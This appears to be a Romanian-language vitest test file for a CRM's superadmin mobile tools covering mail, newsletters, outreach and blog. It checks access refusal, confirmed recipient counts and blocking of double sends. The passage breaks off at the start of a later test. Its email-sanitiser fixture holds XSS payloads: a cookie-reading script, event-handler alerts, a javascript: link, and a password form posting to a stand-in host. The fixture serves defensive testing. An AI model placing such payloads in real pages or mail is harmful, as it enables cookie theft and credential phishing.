// SA3 — uneltele de comunicare ale administratorului de platformă, chemate de telefon: refuz pentru orice cont care nu
// este superadmin înaintea oricărei citiri, confirmarea cu numărul de destinatari dat de server, apăsarea dublă care
// nu trimite de două ori, e-mailul primit cu conținut periculos, formatarea articolului păstrată și contractul
// (numai adăugiri). Baza de date și nucleele site-ului sunt simulate: niciun e-mail, newsletter sau campanie nu
// pleacă, nici de test, și niciun articol sau noutate reală nu este atinsă.
import { execSync } from "node:child_process";
import { readFileSync } from "node:fs";

import { beforeEach, describe, expect, it, vi } from "vitest";

import * as schemas from "@/lib/api-schemas/mobile-platform-comm";
import { contractBreaks, type ContractOp } from "@/lib/mobile-contract-compare";

const ME = "66666666-6666-4666-8666-666666666666";
const ANN = "11111111-1111-4111-8111-111111111111";
const LIST = "22222222-2222-4222-8222-222222222222";
const CAMPAIGN = "33333333-3333-4333-8333-333333333333";
const RECIPIENT = "44444444-4444-4444-8444-444444444444";
const THREAD = "55555555-5555-4555-8555-555555555555";
const ATTACHMENT = "77777777-7777-4777-8777-777777777777";
const POST = "88888888-8888-4888-8888-888888888888";
const NEWS = "99999999-9999-4999-8999-999999999999";
const MAILBOX = "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa";
const BASE = "https://crm.example.com";

const cores = vi.hoisted(() => ({
  mailboxes: vi.fn(), threads: vi.fn(), countThreads: vi.fn(), messages: vi.fn(), readThread: vi.fn(), attachmentUrl: vi.fn(),
  markRead: vi.fn(), setStatus: vi.fn(), trash: vi.fn(), restore: vi.fn(), trashedIds: vi.fn(), previewPurge: vi.fn(), purge: vi.fn(),
  lists: vi.fn(), detail: vi.fn(), campaign: vi.fn(), saveCampaign: vi.fn(), outreachTest: vi.fn(), progress: vi.fn(), control: vi.fn(), recipientAction: vi.fn(), exclude: vi.fn(),
  start: vi.fn(), schedule: vi.fn(), kick: vi.fn(), sendMail: vi.fn(),
  blogList: vi.fn(), blogGet: vi.fn(), blogSave: vi.fn(), blogDelete: vi.fn(), impersonation: vi.fn(),
}));
vi.mock("@tanstack/react-start", async (original) => ({ ...(await original<typeof import("@tanstack/react-start")>()), createServerFn: () => { const b = { middleware: () => b, inputValidator: () => b, handler: (fn: unknown) => fn }; return b; } }));
vi.mock("@/integrations/supabase/auth-middleware", () => ({ requireSupabaseAuth: {} }));
vi.mock("@/integrations/supabase/client.server", () => ({ supabaseAdmin: { privileged: true } }));
vi.mock("@/lib/impersonation.functions", () => ({ assertNoActiveImpersonation: cores.impersonation }));
vi.mock("@/lib/mail-center.server", () => ({ listMailboxes: cores.mailboxes, listThreads: cores.threads, countThreads: cores.countThreads, listMessages: cores.messages, readThread: cores.readThread, attachmentUrl: cores.attachmentUrl }));
vi.mock("@/lib/mail-center-admin.server", () => ({ THREAD_STATUSES: ["open", "archived", "spam"], markThreadRead: cores.markRead, setThreadStatus: cores.setStatus }));
vi.mock("@/lib/mail-trash.server", () => ({ trashThreads: cores.trash, restoreThreads: cores.restore, trashedThreadIds: cores.trashedIds, previewPurge: cores.previewPurge, purgeThreads: cores.purge }));
vi.mock("@/lib/outreach.server", () => ({
  outreachListsCore: cores.lists, outreachDetailCore: cores.detail, outreachCampaignCore: cores.campaign, outreachSaveCampaignCore: cores.saveCampaign, outreachTestCore: cores.outreachTest,
  outreachProgressCore: cores.progress, outreachControlCore: cores.control, outreachRecipientActionCore: cores.recipientAction, outreachExcludeCore: cores.exclude,
}));
vi.mock("@/lib/announcements/send-actions.server", () => ({ startAnnouncementCore: cores.start, scheduleAnnouncementCore: cores.schedule, kickAnnouncementsCore: cores.kick }));
vi.mock("@/lib/announcements/worker.server", () => ({ sendAnnouncementMail: cores.sendMail }));
vi.mock("@/lib/blog-admin.server", () => ({ listAdminBlogPostsCore: cores.blogList, getAdminBlogPostCore: cores.blogGet, saveBlogPostCore: cores.blogSave, deleteBlogPostCore: cores.blogDelete }));

import { COMM_CONFIRM_FIRST, MAIL_TEXT, NEWSLETTER_TEXT, OUTREACH_TEXT, countChanged, mailBody, mailHtmlToText, newsletterSectionForm, sectionWithValues } from "@/lib/mobile-platform-comm";
import { mobilePlatformCommTool, mobilePlatformCommToolAct, postAsSave, type CommActAsk, type CommAsk } from "@/lib/mobile-platform-comm.server";

type Account = "superadmin" | "administrator de agenție" | "agent" | "cont fără drepturi";
const ROLE: Record<Account, { data: unknown; error: { message: string } | null }> = {
  superadmin: { data: true, error: null },
  "administrator de agenție": { data: false, error: null },
  agent: { data: false, error: null },
  "cont fără drepturi": { data: null, error: { message: "permission denied" } },
};
const OTHERS: Account[] = ["administrator de agenție", "agent", "cont fără drepturi"];

const SECTIONS = [
  { type: "titlu", label: "Funcții noi", title: "Versiunea inventată 9.9", subtitle: "Ce aduce versiunea de probă.", habi: true },
  { type: "text", text: "Bună, {prenume},\n\nAcesta este un text inventat pentru teste." },
  { type: "lista", rows: [{ icon: "nou", title: "Prima noutate inventată", text: "O propoziție de probă." }] },
];
const announcementRow = (over: Record<string, unknown> = {}) => ({
  id: ANN, status: "draft", category: "features", subject: "Noutăți inventate", body: "Text inventat.", button_label: null, button_url: null, cover_path: null, cover_alt: null, materials: [], sections: SECTIONS,
  audience: "admins", organization_ids: null, in_app: false, scheduled_at: null, send_hold: null, send_hold_until: null, created_by: ME, ...over,
});
type State = { announcement: Record<string, unknown> | null; preview: { recipients: number; unsubscribed: number; agencies: number } | null; news: Record<string, unknown> | null; recipient: Record<string, unknown> | null; counts: Record<string, number>; retried: number };
const fresh = (): State => ({ announcement: announcementRow(), preview: { recipients: 13, unsubscribed: 1, agencies: 5 }, news: { id: NEWS, title: "Noutate inventată", body: "Text scurt inventat.", link_url: null, published: false, published_at: null, created_at: "2027-01-01T08:00:00.000Z" }, recipient: { id: RECIPIENT, agency_name: "Agenția Probă", email: "contact@agentia-proba.example", city: "Cluj-Napoca", region: "Cluj", phone: "", website: "", address_type: "", source_url: "", status: "failed", created_at: "2027-01-01T08:00:00.000Z", sent_at: null, error: "Adresă respinsă" }, counts: {}, retried: 0 });

/** O bază de date simulată: ține minte ce s-a scris și răspunde din `state`. */
function fakeDb(account: Account, state: State = fresh()) {
  const writes: { table: string; op: string; value: unknown }[] = [];
  const from = vi.fn((table: string) => {
    let op = "select";
    let status: string | null = null;
    const one = () => {
      if (table === "agency_announcements") return op === "select" || op === "insert" || op === "update" ? state.announcement : null;
      if (table === "habitoo_news") return state.news;
      if (table === "outreach_recipients") return state.recipient;
      if (table === "outreach_lists") return { name: "Listă inventată" };
      if (table === "profiles") return { full_name: "Ana Probă" };
      return null;
    };
    const q: Record<string, unknown> = {};
    for (const method of ["select", "neq", "not", "order", "limit", "range", "in", "is", "or"]) q[method] = () => q;
    q["eq"] = (column: string, value: string) => { if (column === "status") status = value; return q; };
    for (const write of ["insert", "update", "delete"]) q[write] = (value?: unknown) => { op = write; writes.push({ table, op: write, value }); return q; };
    q["maybeSingle"] = async () => ({ data: one(), error: null });
    q["single"] = async () => ({ data: one(), error: null });
    q["then"] = (resolve: (v: unknown) => unknown) => resolve({ data: table === "habitoo_news" && state.news ? [state.news] : [], count: state.counts[status ?? "total"] ?? 0, error: null });
    return q;
  });
  const rpcCalls: { name: string; args: unknown }[] = [];
  const rpc = vi.fn(async (name: string, args?: unknown) => {
    if (name !== "is_superadmin") rpcCalls.push({ name, args });
    if (name === "is_superadmin") return ROLE[account];
    if (name === "agency_announcement_preview") return { data: state.preview, error: null };
    if (name === "agency_announcement_retry_failed") return { data: state.retried, error: null };
    if (name === "agency_announcement_overview") return { data: { agencies_total: 40, agencies_subscribed: 37, sent_this_month: 2, last_subject: "Subiect inventat", last_clicked_agencies: 6 }, error: null };
    return { data: [], error: null };
  });
  const storage = { from: () => ({ list: async () => ({ data: [], error: null }), remove: async () => ({ data: [], error: null }) }) };
  return { db: { from, rpc, storage } as never, from, rpc, rpcCalls, writes, state };
}
const caller = { userId: ME, email: async () => "admin@habitoo-proba.example" };
const act = (db: never, input: CommActAsk) => mobilePlatformCommToolAct(db, caller, BASE, input);

const CONTENT = "## Titlu inventat\n\nUn paragraf cu **aldin** și [un link](https://exemplu.invalid).\n\n- primul punct\n- al doilea punct\n\n> Un citat de probă.\n\n![Descriere](https://exemplu.invalid/poza.jpg)\n\n### Subtitlu\n\n1. unu\n2. doi";
const post = (over: Record<string, unknown> = {}) => ({
  id: POST, slug: "articol-inventat", title: "Articol inventat", excerpt: "Un rezumat inventat pentru teste.", content: CONTENT, contentHtml: "<h2>Titlu inventat</h2><p>Un paragraf.</p>", cover_image_url: "/api/public/blog-media/coperta.jpg",
  category: "CRM", author_name: "Echipa Probă", status: "draft", published_at: null, reading_minutes: 1, seo_title: null, seo_description: null, faq: [{ q: "O întrebare inventată?", a: "Un răspuns inventat." }],
  summary_points: ["Prima idee inventată", "A doua idee inventată", "A treia idee inventată"], created_at: "2027-01-01T08:00:00.000Z", updated_at: "2027-01-01T08:00:00.000Z", ...over,
});
const campaign = (over: Record<string, unknown> = {}) => ({ id: CAMPAIGN, list_id: LIST, name: "Campanie inventată", subject: "Subiect inventat", body_text: "Bună, {{agency_name}}!", sender_name: "Habitoo", footer_text: "Subsol inventat", status: "ready", updated_at: "2027-01-01T08:00:00.000Z", ...over });
const progress = (over: Record<string, unknown> = {}) => ({ status: "ready", daily_limit: 100, window_start: "09:00", window_end: "17:00", weekdays_only: true, delay_seconds: 20, counts: { pending: 42, sent: 0 }, total: 42, sent_today: 0, last_sent_at: null, last_error: null, paused_reason: null, ...over });
const thread = (over: Record<string, unknown> = {}) => ({ id: THREAD, mailbox_id: MAILBOX, subject: "Întrebare inventată", participants: ["client@exemplu.invalid"], message_count: 1, unread_count: 1, last_message_at: "2027-01-02T08:00:00.000Z", last_direction: "inbound", status: "open", ...over });
const DANGEROUS = `<html><head><style>p{color:red}</style><script>window.furt = document.cookie</script></head><body onload="alert(1)"><p>Bună ziua,</p><p>Vă scriu despre <b>abonament</b>.</p><img src="https://urmarire.invalid/pixel.gif" onerror="alert(2)"><a href="javascript:alert(3)">Apasă aici</a> <a href="https://exemplu.invalid/oferta">Oferta</a><iframe src="https://rau.invalid"></iframe><form action="https://rau.invalid"><input name="parola"></form><script>alert(4)</body></html>`;
const message = (over: Record<string, unknown> = {}) => ({ id: "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb", mailbox_id: MAILBOX, thread_id: THREAD, direction: "inbound", status: "received", delivery_status: "", from_email: "client@exemplu.invalid", from_name: "Client Inventat", to_emails: ["contact@habitoo-proba.example"], cc_emails: [], reply_to: null, subject: "Întrebare inventată", text_body: null, html_body: DANGEROUS, stripped_text: null, has_attachments: true, sent_at: null, received_at: "2027-01-02T08:00:00.000Z", delivered_at: null, last_error: null, created_at: "2027-01-02T08:00:00.000Z", ...over });

beforeEach(() => {
  for (const fn of Object.values(cores)) fn.mockReset();
  cores.impersonation.mockResolvedValue(undefined);
  cores.mailboxes.mockResolvedValue([{ id: MAILBOX, address: "contact@habitoo-proba.example", display_name: null, scope: "platform", organization_id: null, is_active: true }]);
  cores.threads.mockResolvedValue([{ ...thread(), preview: "Vă scriu despre abonament.", has_attachments: true }]);
  cores.countThreads.mockResolvedValue(1);
  cores.messages.mockResolvedValue([]);
  cores.readThread.mockResolvedValue({ thread: thread(), messages: [message()], attachments: [{ id: ATTACHMENT, message_id: message().id, filename: "oferta.pdf", content_type: "application/pdf", size_bytes: 204800, status: "stored", rejected_reason: null }] });
  cores.attachmentUrl.mockResolvedValue({ url: "https://storage.invalid/semnat?token=t", filename: "oferta.pdf", error: null });
  cores.markRead.mockResolvedValue({ ok: true, unreadCount: 0, error: null });
  cores.setStatus.mockResolvedValue({ ok: true, error: null });
  cores.trash.mockResolvedValue({ ok: true, count: 1, error: null });
  cores.restore.mockResolvedValue({ ok: true, count: 1, error: null });
  cores.trashedIds.mockResolvedValue([THREAD]);
  cores.previewPurge.mockResolvedValue({ ok: true, threads: 1, messages: 3, threadIds: [THREAD], error: null });
  cores.purge.mockResolvedValue({ ok: true, threads: 1, messages: 3, attachments: 1, error: null });
  cores.lists.mockResolvedValue([{ id: LIST, name: "Listă inventată", created_at: "2027-01-01T08:00:00.000Z", total: 42, counts: { pending: 42, sent: 0, failed: 0, bounced: 0, unsubscribed: 0 } }]);
  cores.detail.mockResolvedValue({ name: "Listă inventată", total: 1, cities: ["Cluj-Napoca"], rows: [fresh().recipient] });
  cores.campaign.mockResolvedValue({ campaign: campaign(), recipient: { agency_name: "Agenția Probă", city: "Cluj-Napoca", email: "contact@agentia-proba.example", unsubscribe_token: "t".repeat(32) } });
  cores.progress.mockResolvedValue(progress());
  cores.control.mockResolvedValue({ status: "sending" });
  cores.saveCampaign.mockResolvedValue({ id: CAMPAIGN });
  cores.outreachTest.mockResolvedValue({ ok: true });
  cores.recipientAction.mockResolvedValue({ ok: true });
  cores.exclude.mockResolvedValue({ ok: true });
  cores.start.mockResolvedValue({ counts: { total: 13, pending: 13, sent: 0, failed: 0, skipped: 0 }, firstRun: null });
  cores.schedule.mockResolvedValue({ ok: true });
  cores.kick.mockResolvedValue({ sent: 0, failed: 0, stopped: "idle" });
  cores.sendMail.mockResolvedValue({ ok: true });
  cores.blogList.mockResolvedValue([post()]);
  cores.blogGet.mockResolvedValue(post());
  cores.blogSave.mockImplementation(async (data: Record<string, unknown>) => ({ ...post(), ...data }));
  cores.blogDelete.mockResolvedValue({ ok: true });
});

const TOOLS: CommAsk[] = [
  { tool: "mail" }, { tool: "mail-thread", id: THREAD }, { tool: "outreach" }, { tool: "outreach-list", id: LIST }, { tool: "outreach-recipient", id: `${LIST}:${RECIPIENT}` }, { tool: "outreach-preview", id: LIST },
  { tool: "newsletter" }, { tool: "newsletter-item", id: ANN }, { tool: "newsletter-section", id: `${ANN}:1` }, { tool: "newsletter-recipients", id: ANN }, { tool: "newsletter-preview", id: ANN },
  { tool: "news" }, { tool: "news-item", id: NEWS }, { tool: "blog" }, { tool: "blog-post", id: POST }, { tool: "blog-preview", id: POST },
  { tool: "newsletter-item", id: ANN, form: "schedule" }, { tool: "blog-post", id: POST, form: "content" }, { tool: "outreach-list", id: LIST, form: "message" },
];
const ACTIONS: CommActAsk[] = [
  { tool: "mail", action: "purge-all", confirmed: true, target: "n:1" }, { tool: "mail-thread", id: THREAD, action: "attachment", target: ATTACHMENT }, { tool: "mail-thread", id: THREAD, action: "unread" },
  { tool: "mail-thread", id: THREAD, action: "status", target: "archived" }, { tool: "mail-thread", id: THREAD, action: "trash" }, { tool: "mail-thread", id: THREAD, action: "restore" }, { tool: "mail-thread", id: THREAD, action: "purge", confirmed: true },
  { tool: "outreach-list", id: LIST, action: "message", values: { name: "N", subject: "S", body_text: "B", sender_name: "H", footer_text: "F" } }, { tool: "outreach-list", id: LIST, action: "test", values: { to: "test@exemplu.invalid" } },
  { tool: "outreach-list", id: LIST, action: "settings", values: { daily_limit: "50", delay_seconds: "30", window_start: "09:00", window_end: "17:00", weekdays_only: "true" } },
  { tool: "outreach-list", id: LIST, action: "start", confirmed: true, target: "n:42" }, { tool: "outreach-list", id: LIST, action: "pause" }, { tool: "outreach-list", id: LIST, action: "resume" },
  { tool: "outreach-recipient", id: `${LIST}:${RECIPIENT}`, action: "retry" }, { tool: "outreach-recipient", id: `${LIST}:${RECIPIENT}`, action: "bounce" }, { tool: "outreach-recipient", id: `${LIST}:${RECIPIENT}`, action: "exclude", confirmed: true },
  { tool: "newsletter", action: "new", values: { template: "version" } }, { tool: "newsletter-item", id: ANN, action: "content", values: { subject: "Alt subiect" } }, { tool: "newsletter-item", id: ANN, action: "audience", values: { audience: "all_users" } },
  { tool: "newsletter-item", id: ANN, action: "add", values: { type: "text" } }, { tool: "newsletter-item", id: ANN, action: "test" }, { tool: "newsletter-item", id: ANN, action: "schedule", confirmed: true, values: { day: "2099-01-15", time: "09:30" } },
  { tool: "newsletter-item", id: ANN, action: "unschedule" }, { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target: "n:13" }, { tool: "newsletter-item", id: ANN, action: "retry", confirmed: true, target: "n:2" },
  { tool: "newsletter-item", id: ANN, action: "delete", confirmed: true }, { tool: "newsletter-section", id: `${ANN}:1`, action: "edit", values: { text: "Alt text" } }, { tool: "newsletter-section", id: `${ANN}:1`, action: "remove", confirmed: true },
  { tool: "news", action: "new", values: { title: "Titlu" } }, { tool: "news-item", id: NEWS, action: "edit", values: { title: "Titlu" } }, { tool: "news-item", id: NEWS, action: "toggle" },
  { tool: "blog", action: "new", values: { title: "Articol nou inventat", excerpt: "Un rezumat inventat.", content: CONTENT, category: "CRM", author_name: "Echipa Probă" } },
  { tool: "blog-post", id: POST, action: "fields", values: { title: "Alt titlu" } }, { tool: "blog-post", id: POST, action: "content", values: { content: `${CONTENT}\n\nÎncă un rând.` } },
  { tool: "blog-post", id: POST, action: "toggle", confirmed: true }, { tool: "blog-post", id: POST, action: "delete", confirmed: true },
];
const status = (problem: unknown) => (problem as { status?: number }).status;
const touched = () => Object.entries(cores).filter(([name, fn]) => name !== "impersonation" && fn.mock.calls.length > 0).map(([name]) => name);

describe("SA3 numai superadminul", () => {
  for (const account of OTHERS) {
    it(`${account}: fiecare ecran este refuzat înaintea oricărei citiri`, async () => {
      for (const ask of TOOLS) {
        const fake = fakeDb(account);
        const problem = await mobilePlatformCommTool(fake.db, BASE, ask).catch((e: unknown) => e);
        expect([ask.tool, ask.form ?? "", status(problem), (problem as Error).message]).toEqual([ask.tool, ask.form ?? "", 403, "Acces rezervat administratorului platformei."]);
        expect(fake.from, ask.tool).not.toHaveBeenCalled();
        expect(fake.rpcCalls, ask.tool).toEqual([]);
      }
      expect(touched()).toEqual([]);
    });
    it(`${account}: fiecare acțiune este refuzată și nu schimbă nimic`, async () => {
      for (const ask of ACTIONS) {
        const fake = fakeDb(account);
        const problem = await act(fake.db, ask).catch((e: unknown) => e);
        expect([ask.tool, ask.action, status(problem)]).toEqual([ask.tool, ask.action, 403]);
        expect(fake.writes, `${ask.tool}:${ask.action}`).toEqual([]);
        expect(fake.rpcCalls, `${ask.tool}:${ask.action}`).toEqual([]);
      }
      expect(touched()).toEqual([]);
    });
  }
  it("superadminul trece: fiecare ecran respectă schema trimisă telefonului", async () => {
    for (const ask of TOOLS) {
      const view = await mobilePlatformCommTool(fakeDb("superadmin").db, BASE, ask);
      expect(schemas.CommToolView.safeParse(view).success, ask.tool).toBe(true);
      expect(view.tool).toBe(ask.tool);
    }
  });
  it("cât timp administratorul lucrează în contul altcuiva, nicio acțiune nu trece", async () => {
    cores.impersonation.mockRejectedValue(new Error("Ieși întâi din contul utilizatorului."));
    const fake = fakeDb("superadmin");
    await expect(act(fake.db, { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target: "n:13" })).rejects.toMatchObject({ status: 409 });
    expect(cores.start).not.toHaveBeenCalled();
  });
});

describe("SA3 trimiterea unui newsletter: confirmarea cu numărul de destinatari dat de server", () => {
  it("întrebarea de pe ecran poartă numărul citit de server, iar rândul îl duce înapoi", async () => {
    const view = await mobilePlatformCommTool(fakeDb("superadmin").db, BASE, { tool: "newsletter-item", id: ANN });
    const send = view.sections.flatMap((s) => s.items).find((i) => i.id === "send");
    expect(send?.label).toBe("Trimite la 5 agenții");
    expect(send?.ask?.question).toBe("Trimiți către 13 destinatari din 5 agenții?");
    expect(send?.ask?.warning).toBe(NEWSLETTER_TEXT.sendWarning);
    expect(send?.target).toBe("n:13");
    expect(send?.refusal).toBeNull();
  });
  it("fără confirmare nu pleacă nimic", async () => {
    const fake = fakeDb("superadmin");
    await expect(act(fake.db, { tool: "newsletter-item", id: ANN, action: "send", target: "n:13" })).rejects.toMatchObject({ status: 400, message: COMM_CONFIRM_FIRST });
    expect(cores.start).not.toHaveBeenCalled();
  });
  it("alt număr decât cel de pe server: refuz cu numărul de acum, fără trimitere", async () => {
    const fake = fakeDb("superadmin");
    for (const target of ["n:12", "n:14", undefined, "13", "n:13 "]) {
      await expect(act(fake.db, { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target })).rejects.toMatchObject({ status: 409, message: countChanged(13) });
    }
    expect(countChanged(13)).toBe("Numărul de destinatari s-a schimbat: acum sunt 13 destinatari. Verifică și confirmă din nou.");
    expect(cores.start).not.toHaveBeenCalled();
  });
  it("numărul confirmat este cel de acum: trimiterea pornește o dată, prin nucleul site-ului", async () => {
    const fake = fakeDb("superadmin");
    const result = await act(fake.db, { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target: "n:13" });
    expect(result).toMatchObject({ done: true, message: "Trimiterea a pornit către 13 destinatari." });
    expect(cores.start).toHaveBeenCalledTimes(1);
    expect(cores.start.mock.calls[0]?.[1]).toBe(ANN);
  });
  it("niciun destinatar sau număr necitit: refuz", async () => {
    const none = fakeDb("superadmin", { ...fresh(), preview: { recipients: 0, unsubscribed: 0, agencies: 0 } });
    await expect(act(none.db, { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target: "n:0" })).rejects.toMatchObject({ status: 409, message: NEWSLETTER_TEXT.noRecipients });
    const unread = fakeDb("superadmin", { ...fresh(), preview: null });
    await expect(act(unread.db, { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target: "n:13" })).rejects.toMatchObject({ status: 409 });
    expect(cores.start).not.toHaveBeenCalled();
  });
  it("un text de completat rămas din model oprește trimiterea și programarea, cu propoziția site-ului", async () => {
    const state = { ...fresh(), announcement: announcementRow({ subject: "[Scrie subiectul]", sections: [{ type: "titlu", label: "", title: "[Scrie titlul]", subtitle: "", habi: true }] }) };
    const view = await mobilePlatformCommTool(fakeDb("superadmin", state).db, BASE, { tool: "newsletter-item", id: ANN });
    const items = view.sections.flatMap((s) => s.items);
    expect(items.find((i) => i.id === "send")?.refusal).toMatch(/text de completat/);
    expect(items.find((i) => i.form === "schedule")).toBeUndefined();
    await expect(act(fakeDb("superadmin", state).db, { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target: "n:13" })).rejects.toMatchObject({ status: 400 });
    expect(cores.start).not.toHaveBeenCalled();
  });
});

describe("SA3 apăsarea dublă nu trimite de două ori", () => {
  it("newsletter: a doua cerere găsește trimiterea pornită și nu mai pornește nimic", async () => {
    const fake = fakeDb("superadmin");
    cores.start.mockImplementation(async () => { fake.state.announcement = announcementRow({ status: "sending" }); return { counts: { total: 13, pending: 13, sent: 0, failed: 0, skipped: 0 }, firstRun: null }; });
    const ask: CommActAsk = { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target: "n:13" };
    const first = await act(fake.db, ask);
    const second = await act(fake.db, ask);
    expect(first.done).toBe(true);
    expect(second).toMatchObject({ done: false, message: NEWSLETTER_TEXT.already });
    expect(cores.start).toHaveBeenCalledTimes(1);
    expect(second.view?.sections.flatMap((s) => s.items).find((i) => i.id === "send")).toBeUndefined();
  });
  it("newsletter trimis sau în trimitere: „Trimite” nu mai există și cererea nu face nimic", async () => {
    for (const state of ["sending", "sent"]) {
      const fake = fakeDb("superadmin", { ...fresh(), announcement: announcementRow({ status: state }) });
      expect(await act(fake.db, { tool: "newsletter-item", id: ANN, action: "send", confirmed: true, target: "n:13" })).toMatchObject({ done: false });
    }
    expect(cores.start).not.toHaveBeenCalled();
  });
  it("campanie: pornirea cere confirmare și numărul celor în așteptare; a doua cerere nu mai pornește", async () => {
    const fake = fakeDb("superadmin");
    const view = await mobilePlatformCommTool(fake.db, BASE, { tool: "outreach-list", id: LIST });
    const start = view.sections.flatMap((s) => s.items).find((i) => i.id === "start");
    expect(start?.ask?.question).toBe("Pornești trimiterea către 42 de destinatari?");
    expect(start?.target).toBe("n:42");
    await expect(act(fake.db, { tool: "outreach-list", id: LIST, action: "start", target: "n:42" })).rejects.toMatchObject({ status: 400, message: COMM_CONFIRM_FIRST });
    await expect(act(fake.db, { tool: "outreach-list", id: LIST, action: "start", confirmed: true, target: "n:40" })).rejects.toMatchObject({ status: 409, message: countChanged(42) });
    expect(cores.control).not.toHaveBeenCalled();
    cores.control.mockImplementation(async () => { cores.progress.mockResolvedValue(progress({ status: "sending" })); return { status: "sending" }; });
    const ask: CommActAsk = { tool: "outreach-list", id: LIST, action: "start", confirmed: true, target: "n:42" };
    expect(await act(fake.db, ask)).toMatchObject({ done: true, message: OUTREACH_TEXT.started });
    expect(await act(fake.db, ask)).toMatchObject({ done: false, message: OUTREACH_TEXT.already });
    expect(cores.control).toHaveBeenCalledTimes(1);
    expect(cores.control.mock.calls[0]?.[1]).toEqual({ campaignId: CAMPAIGN, action: "start" });
  });
  it("„Reia cei eșuați” cere confirmare cu numărul lor", async () => {
    const state = { ...fresh(), announcement: announcementRow({ status: "sent" }), counts: { total: 13, sent: 11, failed: 2, skipped: 0 }, retried: 2 };
    const fake = fakeDb("superadmin", state);
    // Numărătoarea simulată răspunde la fel pentru „eșuate” și „eșuate care se pot relua”.
    const view = await mobilePlatformCommTool(fake.db, BASE, { tool: "newsletter-item", id: ANN });
    const retry = view.sections.flatMap((s) => s.items).find((i) => i.id === "retry");
    expect(retry?.ask?.question).toBe("Reiei trimiterea către 2 destinatari?");
    await expect(act(fake.db, { tool: "newsletter-item", id: ANN, action: "retry", target: "n:2" })).rejects.toMatchObject({ status: 400 });
    await expect(act(fake.db, { tool: "newsletter-item", id: ANN, action: "retry", confirmed: true, target: "n:5" })).rejects.toMatchObject({ status: 409 });
    expect(fake.rpcCalls.some((c) => c.name === "agency_announcement_retry_failed")).toBe(false);
    expect(await act(fake.db, { tool: "newsletter-item", id: ANN, action: "retry", confirmed: true, target: "n:2" })).toMatchObject({ done: true, message: "2 destinatari reluați." });
  });
});

describe("SA3 programarea, testul și ciorna", () => {
  it("programarea cere dată și oră valide, din viitor, apoi confirmare", async () => {
    const fake = fakeDb("superadmin");
    const at = (values: Record<string, string>, confirmed = true) => act(fake.db, { tool: "newsletter-item", id: ANN, action: "schedule", confirmed, values });
    await expect(at({ day: "15.01.2099", time: "09:30" })).rejects.toMatchObject({ status: 400, message: NEWSLETTER_TEXT.scheduleWhen });
    await expect(at({ day: "2020-01-15", time: "09:30" })).rejects.toMatchObject({ status: 400, message: NEWSLETTER_TEXT.scheduleFuture });
    await expect(at({ day: "2099-01-15", time: "09:30" }, false)).rejects.toMatchObject({ status: 400, message: COMM_CONFIRM_FIRST });
    expect(cores.schedule).not.toHaveBeenCalled();
    expect((await at({ day: "2099-01-15", time: "09:30" })).done).toBe(true);
    // 09:30 ora României, iarna, este 07:30 UTC.
    expect(cores.schedule.mock.calls[0]?.slice(1)).toEqual([ANN, "2099-01-15T07:30:00.000Z"]);
    const form = (await mobilePlatformCommTool(fake.db, BASE, { tool: "newsletter-item", id: ANN, form: "schedule" })).form;
    expect(form?.ask?.question).toBe("Programezi pentru 13 destinatari din 5 agenții?");
  });
  it("testul pleacă numai la adresa contului care apasă, prin nucleul site-ului", async () => {
    const fake = fakeDb("superadmin");
    const result = await act(fake.db, { tool: "newsletter-item", id: ANN, action: "test" });
    expect(result).toMatchObject({ done: true, message: "Testul a fost trimis la admin@habitoo-proba.example." });
    expect(cores.sendMail).toHaveBeenCalledTimes(1);
    expect(cores.sendMail.mock.calls[0]?.[0]).toMatchObject({ to: "admin@habitoo-proba.example" });
    expect(cores.start).not.toHaveBeenCalled();
  });
  it("ștergerea ciornei cere confirmare, iar un newsletter trimis nu se șterge și nu se editează", async () => {
    const fake = fakeDb("superadmin");
    await expect(act(fake.db, { tool: "newsletter-item", id: ANN, action: "delete" })).rejects.toMatchObject({ status: 400, message: COMM_CONFIRM_FIRST });
    expect(fake.writes).toEqual([]);
    expect(await act(fake.db, { tool: "newsletter-item", id: ANN, action: "delete", confirmed: true })).toMatchObject({ gone: true, message: NEWSLETTER_TEXT.deleted });
    const sent = fakeDb("superadmin", { ...fresh(), announcement: announcementRow({ status: "sent" }) });
    await expect(act(sent.db, { tool: "newsletter-item", id: ANN, action: "delete", confirmed: true })).rejects.toMatchObject({ status: 409, message: NEWSLETTER_TEXT.notDraft });
    await expect(act(sent.db, { tool: "newsletter-item", id: ANN, action: "content", values: { subject: "Alt subiect" } })).rejects.toMatchObject({ status: 409 });
    expect(sent.writes).toEqual([]);
  });
  it("o secțiune editată păstrează ce formularul nu are, iar regula site-ului refuză ce este greșit", async () => {
    const list = SECTIONS[2] as never;
    expect(sectionWithValues(list, { title0: "Titlu schimbat" })).toEqual({ type: "lista", rows: [{ icon: "nou", title: "Titlu schimbat", text: "O propoziție de probă." }] });
    expect(newsletterSectionForm(list)?.sections[0]?.fields.map((f) => f.key)).toEqual(["icon0", "title0", "text0"]);
    const fake = fakeDb("superadmin");
    await expect(act(fake.db, { tool: "newsletter-section", id: `${ANN}:1`, action: "edit", values: { text: "" } })).rejects.toMatchObject({ status: 400 });
    expect(fake.writes).toEqual([]);
    expect((await act(fake.db, { tool: "newsletter-section", id: `${ANN}:1`, action: "edit", values: { text: "Text nou inventat." } })).done).toBe(true);
    const written = fake.writes[0]?.value as { sections: { type: string; text?: string }[]; body: string };
    expect(written.sections.map((s) => s.type)).toEqual(["titlu", "text", "lista"]);
    expect(written.sections[1]?.text).toBe("Text nou inventat.");
  });
});

describe("SA3 e-mailul primit cu conținut periculos", () => {
  it("din HTML rămâne numai textul: fără scripturi, stiluri, cadre, formulare, atribute sau imagini", () => {
    const { text, images } = mailHtmlToText(DANGEROUS);
    expect(text).toBe("Bună ziua,\nVă scriu despre abonament.\nApasă aici Oferta (https://exemplu.invalid/oferta)");
    expect(images).toBe(1);
    expect(text).not.toMatch(/<|>|script|cookie|alert|onerror|onload|javascript:|urmarire|rau\.invalid|parola/i);
  });
  it("etichete rămase deschise, entități și linkuri ascunse nu scot cod la iveală", () => {
